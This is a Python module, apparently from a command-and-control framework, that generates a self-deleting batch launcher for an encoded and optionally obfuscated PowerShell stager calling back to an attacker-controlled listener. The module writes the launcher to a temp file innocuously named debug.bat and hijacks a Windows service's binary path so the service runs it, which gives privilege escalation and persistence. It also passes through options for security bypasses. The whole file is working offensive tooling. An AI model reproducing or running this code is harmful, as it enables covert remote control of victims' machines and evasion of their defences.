from simaptic.server.core.db.base import SessionLocal
from simaptic.server.core.exceptions import (
    ModuleValidationException,
    StagerGenerationException,
)
from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult

MAX_BAT_LAUNCHER_CHARS = 8192


def _bat_launcher(  # noqa: PLR0913
    main_menu,
    listener_name,
    *,
    delete=True,
    obfuscate=False,
    obfuscation_command=r"Token\All\1",
    bypasses="",
):
    """Build a .bat launcher: ``start /B <one-liner>``, self-deleting if ``delete``."""
    with SessionLocal() as db:
        listener = main_menu.listenersv2.get_by_name(db, listener_name)
        host = listener.options["Host"]["Value"]

    if not host:
        raise StagerGenerationException("Error in launcher command generation.")

    launcher = main_menu.stagergenv2.generate_launcher(
        listener_name=listener_name,
        language="powershell",
        encode=True,
        obfuscate=obfuscate,
        obfuscation_command=obfuscation_command,
        bypasses=bypasses,
    )

    if len(launcher) > MAX_BAT_LAUNCHER_CHARS:
        raise StagerGenerationException(
            "Launcher code is greater than 8192 characters."
        )

    code = f"@echo off\nstart /B {launcher}"
    if delete:
        code += '\ntimeout /t 1 > nul\ndel "%~f0"'
    return code


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        params = context.params
        service_name = params["ServiceName"]

        # # get just the code needed for the specified function
        # script = helpers.generate_dynamic_powershell_script(moduleCode, "Write-ServiceEXECMD")

        # generate the .bat launcher code to write out to the specified location
        launcher_code = _bat_launcher(
            context.main_menu,
            params["Listener"],
            delete=params["Delete"],
            obfuscate=params["Obfuscate"],
            obfuscation_command=params["ObfuscateCommand"],
            bypasses=params["Bypasses"],
        )

        # PowerShell code to write the launcher.bat out
        script_end = ';$tempLoc = "$env:temp\\debug.bat"'
        script_end += '\n$batCode = @"\n' + launcher_code + '"@\n'
        script_end += "$batCode | Out-File -Encoding ASCII $tempLoc ;\n"
        script_end += '"Launcher bat written to $tempLoc `n";\n'

        if launcher_code == "":
            raise ModuleValidationException("Error in launcher .bat generation.")

        script_end += (
            '\nInstall-ServiceBinary -ServiceName "'
            + str(service_name)
            + '" -Command "C:\\Windows\\System32\\cmd.exe /C $tempLoc"'
        )

        return context.finish(script_end)
